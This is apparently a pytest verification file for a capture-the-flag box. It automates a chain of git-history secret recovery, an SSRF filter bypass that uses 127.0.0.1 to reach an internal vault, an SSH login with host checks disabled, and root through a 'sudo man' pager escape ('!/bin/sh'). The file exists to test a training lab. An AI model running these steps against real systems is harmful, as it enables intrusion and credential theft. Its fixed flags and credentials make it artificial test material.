"""Phase 24 verification: cloudbreak-legendary-fullstack -- the
Legendary tier of "Cloudbreak Pipeline", the finale that synthesizes
two of this game's own earlier mechanics into one real chain:

1. An exposed .git directory on a decommissioned legacy static site
   (same mechanic as cloudbreak-beginner-gitleak) leaks a cloud-style
   access key that was committed then removed -- recoverable only via
   a real `git clone` + history walk, never present in HEAD's own
   working tree.
2. That stolen access key unlocks a small internal "vault" service
   bound to 127.0.0.1:8700, reachable only through the main app's own
   SSRF-vulnerable /fetch endpoint (same weak "localhost"-substring
   filter every other box in this game uses -- 127.0.0.1 sails
   straight through). The vault hands back a real SSH credential.
3. SSH foothold as vault-ops, who has passwordless sudo on /usr/bin/man
   -- a real GTFOBins pager escape (`sudo man man` then `!/bin/sh`)
   gives a genuine root shell. man-db only ever invokes its pager when
   stdout is an actual terminal (confirmed empirically while building
   this box -- a plain non-interactive `ssh host cmd` makes man dump
   the page directly and skip the pager, so the escape needs a real
   pty, not just a piped command).

Single host, 3 published ports (22 ssh, 80 legacy git-leak site, 5000
the main Flask app) -- no nested_docker, no k8s_secret_exposure, works
on both backends.

10 real flags, climbing difficulty: Flask app recon (flags 1-2) ->
legacy-site recon confirming the exposed .git (flag 3) -> git-history
archaeology recovering the removed access key (flag 4) -> SSRF
reaching the internal vault (flag 5) -> using the stolen key against
the vault for a real SSH credential (flag 6) -> SSH foothold (flag 7)
-> a root-only file read via the man/less pager escape (flag 8) ->
full root shell via the same escape (flags 9-10).

Real HTTP, a real `git clone`, a real SSRF round trip, real SSH, a
real interactive-pty privilege escalation -- no mocks. Requires the
box image already built (ctf-boxes/cloudbreak-legendary-fullstack:latest),
`git` and `sshpass` on PATH, and a running orchestrator reachable at
ORCHESTRATOR_TEST_URL.
"""
import hashlib
import hmac
import os
import secrets as pysecrets
import select
import subprocess
import tempfile
import time

import pytest
import requests

BASE_URL = os.environ.get("ORCHESTRATOR_TEST_URL", "http://127.0.0.1:9100")
BOX_ID = "cloudbreak-legendary-fullstack"
_TEAM_ID_BASE = pysecrets.randbelow(1_000_000)

ACCESS_KEY_ID = "AKIANIMBUSFULLSTACK01"
VAULT_SSH_PASSWORD = "Fullstack-Vault-Rotate-77!"  # fixed/narrative -- only ever recoverable via the stolen vault secret


def expected_flag(secret: str, n: int) -> str:
    digest = hmac.new(secret.encode(), f"{BOX_ID}:{n}".encode(), hashlib.sha256).hexdigest()
    return f"HLC{{{digest[:10]}}}"


def _port(inst: dict, container_port: int) -> int:
    for p in inst["ports"]:
        if p["container_port"] == container_port:
            return p["host_port"]
    raise AssertionError(f"no port {container_port} in instance ports: {inst['ports']}")


def _clone_exposed_git(host: str, port: int) -> str:
    """A real `git clone` against the legacy static site's exposed
    .git directory -- requires the box's own `git update-server-info`
    to have run."""
    tmp = tempfile.mkdtemp()
    dest = os.path.join(tmp, "dump")
    result = subprocess.run(
        ["git", "clone", f"http://{host}:{port}/.git", dest],
        capture_output=True, text=True, timeout=30,
    )
    assert result.returncode == 0, f"git clone of the exposed .git failed: {result.stderr}"
    return dest


def _recover_removed_secret(repo_path: str) -> str:
    log = subprocess.run(
        ["git", "-C", repo_path, "log", "--all", "--format=%H"],
        capture_output=True, text=True, timeout=10,
    )
    commits = log.stdout.strip().splitlines()
    assert len(commits) >= 2, f"expected at least 2 commits in history, got: {commits}"
    first_commit = commits[-1]  # oldest, where secrets.yml was still present
    show = subprocess.run(
        ["git", "-C", repo_path, "show", f"{first_commit}:secrets.yml"],
        capture_output=True, text=True, timeout=10,
    )
    assert show.returncode == 0, f"secrets.yml not recoverable from history: {show.stderr}"
    return show.stdout


def _ssh(host: str, port: int, command: str, timeout: float = 20.0):
    return subprocess.run(
        [
            "sshpass", "-p", VAULT_SSH_PASSWORD, "ssh",
            "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=10",
            "-p", str(port), f"vault-ops@{host}", command,
        ],
        capture_output=True, text=True, timeout=timeout,
    )


def _read_until_idle(fd: int, idle: float = 1.0, timeout: float = 20.0) -> bytes:
    buf = b""
    deadline = time.time() + timeout
    last_data = time.time()
    while True:
        remaining = deadline - time.time()
        if remaining <= 0:
            break
        ready, _, _ = select.select([fd], [], [], min(0.2, remaining))
        if ready:
            try:
                chunk = os.read(fd, 65536)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
            last_data = time.time()
        elif time.time() - last_data >= idle:
            break
    return buf


def _man_privesc(host: str, port: int, commands: list[str], timeout: float = 25.0) -> str:
    """Drives the real `sudo man man` -> `!<cmd>` GTFOBins pager escape
    over an interactive SSH pty. man-db only invokes its pager at all
    when stdout is a real terminal, so this genuinely needs a pty
    (ssh -tt), not just a piped non-interactive command -- confirmed
    empirically while building this box (a plain `ssh host cmd` makes
    man dump the formatted page directly and never touch the pager)."""
    proc = subprocess.Popen(
        [
            "sshpass", "-p", VAULT_SSH_PASSWORD, "ssh", "-tt",
            "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
            "-o", "ConnectTimeout=10",
            "-p", str(port), f"vault-ops@{host}",
        ],
        stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
        bufsize=0,
    )
    out = b""
    try:
        out += _read_until_idle(proc.stdout.fileno(), timeout=timeout)
        proc.stdin.write(b"sudo man man\n")
        proc.stdin.flush()
        out += _read_until_idle(proc.stdout.fileno(), timeout=timeout)
        for cmd in commands:
            proc.stdin.write(f"!{cmd}\n".encode())
            proc.stdin.flush()
            out += _read_until_idle(proc.stdout.fileno(), timeout=timeout)
            proc.stdin.write(b"\n")  # dismiss the pager's "(press RETURN)" prompt
            proc.stdin.flush()
            out += _read_until_idle(proc.stdout.fileno(), timeout=timeout)
        proc.stdin.write(b"q\n")
        proc.stdin.flush()
        out += _read_until_idle(proc.stdout.fileno(), timeout=timeout)
        proc.stdin.write(b"exit\n")
        proc.stdin.flush()
        out += _read_until_idle(proc.stdout.fileno(), timeout=5.0)
    finally:
        try:
            proc.stdin.close()
        except Exception:
            pass
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except Exception:
            proc.kill()
    return out.decode(errors="replace")


@pytest.fixture(params=["docker", "kubernetes"])
def box_instance(request):
    backend = request.param
    team_id = _TEAM_ID_BASE + (1 if backend == "docker" else 2)
    secret = pysecrets.token_hex(32)
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": team_id, "box_id": BOX_ID, "team_secret": secret, "backend": backend},
    )
    r.raise_for_status()
    inst = r.json()
    try:
        yield inst, secret, backend
    finally:
        resp = requests.delete(f"{BASE_URL}/instances/{inst['instance_id']}")
        if not resp.ok:
            raise AssertionError(f"teardown failed to destroy instance: {resp.status_code} {resp.text}")


def test_full_ten_flag_chain(box_instance):
    inst, secret, backend = box_instance
    host = inst["entry_host"]
    web_port, app_port, ssh_port = _port(inst, 80), _port(inst, 5000), _port(inst, 22)
    legacy_base = f"http://{host}:{web_port}"
    app_base = f"http://{host}:{app_port}"

    # Flags 1-2: the main app's own recon.
    docs = requests.get(f"{app_base}/docs", timeout=10).text
    assert expected_flag(secret, 1) in docs
    assert "/fetch?url=" in docs
    changelog = requests.get(f"{app_base}/changelog", timeout=10).text
    assert expected_flag(secret, 2) in changelog

    # Flag 3: the legacy static site's robots.txt, ironically
    # confirming the .git directory's own existence.
    robots = requests.get(f"{legacy_base}/robots.txt", timeout=10).text
    assert expected_flag(secret, 3) in robots
    assert "/.git/" in robots

    # Confirm .git is genuinely exposed, then do a real clone.
    head = requests.get(f"{legacy_base}/.git/HEAD", timeout=10).text
    assert head.startswith("ref:")
    repo_path = _clone_exposed_git(host, web_port)

    # Flag 4: recovering the removed secrets.yml (the access key) from history.
    secrets_content = _recover_removed_secret(repo_path)
    assert expected_flag(secret, 4) in secrets_content
    assert ACCESS_KEY_ID in secrets_content

    # Flag 5: SSRF from the main app reaches the internal-only vault.
    ssrf_health = requests.get(f"{app_base}/fetch", params={"url": f"http://127.0.0.1:8700/vault/health"}, timeout=10).text
    assert expected_flag(secret, 5) in ssrf_health

    # The weak "localhost"-substring filter is bypassed, not absent.
    blocked = requests.get(f"{app_base}/fetch", params={"url": "http://localhost:8700/vault/health"}, timeout=10)
    assert blocked.status_code == 400

    # Without the stolen key, the vault refuses.
    denied = requests.get(
        f"{app_base}/fetch", params={"url": "http://127.0.0.1:8700/vault/get-secret"}, timeout=10
    ).text
    assert "AccessDeniedException" in denied

    # Flag 6: the stolen access key unlocks the real SSH credential.
    secret_resp = requests.get(
        f"{app_base}/fetch",
        params={"url": f"http://127.0.0.1:8700/vault/get-secret?AccessKeyId={ACCESS_KEY_ID}"},
        timeout=10,
    ).text
    assert expected_flag(secret, 6) in secret_resp
    assert VAULT_SSH_PASSWORD in secret_resp
    assert "vault-ops" in secret_resp

    # Flag 7: SSH foothold with the stolen credential.
    user_txt = _ssh(host, ssh_port, "cat user.txt")
    assert user_txt.returncode == 0, user_txt.stderr
    assert expected_flag(secret, 7) in user_txt.stdout
    sudo_l = _ssh(host, ssh_port, "sudo -l")
    assert "/usr/bin/man" in sudo_l.stdout

    # Flag 8: a root-only file, read via the man/less pager escape.
    escalated = _man_privesc(host, ssh_port, ["cat /var/log/deploy-audit.log"])
    assert expected_flag(secret, 8) in escalated

    # Flags 9-10: full root shell via the same escape.
    root_escalated = _man_privesc(
        host, ssh_port, ["cat /root/decommission_notes.txt", "cat /root/root.txt", "id"]
    )
    assert expected_flag(secret, 9) in root_escalated
    assert expected_flag(secret, 10) in root_escalated
    assert "uid=0(root)" in root_escalated


def test_idempotent_create(box_instance):
    inst, secret, backend = box_instance
    r = requests.post(
        f"{BASE_URL}/instances",
        json={
            "team_id": inst["team_id"], "box_id": BOX_ID, "team_secret": "a-different-secret-must-be-ignored",
            "backend": backend,
        },
    )
    r.raise_for_status()
    assert r.json()["instance_id"] == inst["instance_id"]


def test_cross_team_flag_isolation(box_instance):
    inst, secret, backend = box_instance
    team_id_b = inst["team_id"] + 1000
    secret_b = pysecrets.token_hex(32)
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": team_id_b, "box_id": BOX_ID, "team_secret": secret_b, "backend": backend},
    )
    r.raise_for_status()
    inst_b = r.json()
    try:
        host_a, port_a = inst["entry_host"], _port(inst, 5000)
        host_b, port_b = inst_b["entry_host"], _port(inst_b, 5000)
        docs_a = requests.get(f"http://{host_a}:{port_a}/docs", timeout=10).text
        docs_b = requests.get(f"http://{host_b}:{port_b}/docs", timeout=10).text
        assert expected_flag(secret, 1) in docs_a
        assert expected_flag(secret_b, 1) in docs_b
        assert expected_flag(secret, 1) != expected_flag(secret_b, 1)
        assert expected_flag(secret, 1) not in docs_b
    finally:
        resp = requests.delete(f"{BASE_URL}/instances/{inst_b['instance_id']}")
        if not resp.ok:
            raise AssertionError(f"teardown failed to destroy instance: {resp.status_code} {resp.text}")
